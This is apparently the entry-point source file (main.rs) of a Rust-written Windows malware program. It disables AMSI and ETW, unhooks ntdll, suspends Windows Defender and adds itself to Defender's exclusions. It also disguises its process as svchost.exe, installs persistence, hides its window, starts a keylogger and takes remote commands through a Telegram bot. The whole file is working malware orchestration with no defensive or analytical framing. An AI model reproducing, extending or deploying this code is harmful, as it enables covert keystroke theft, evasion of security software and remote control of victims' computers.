#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // mutex single-instance — CreateMutexW returns Result<HANDLE> in 0.52
    unsafe {
        use windows::Win32::System::Threading::CreateMutexW;
        use windows::Win32::Foundation::{GetLastError, ERROR_ALREADY_EXISTS};
        use windows::core::w;
        let mutex = CreateMutexW(None, true, w!("Global\\binevinline-mutex"));
        let last_err = GetLastError();
        match mutex {
            Ok(h) => {
                if last_err == ERROR_ALREADY_EXISTS {
                    return;  // another instance already running
                }
                std::mem::forget(h);  // keep alive for process lifetime
            }
            Err(_) => return,
        }
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    features::persist::setup_persistence();

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
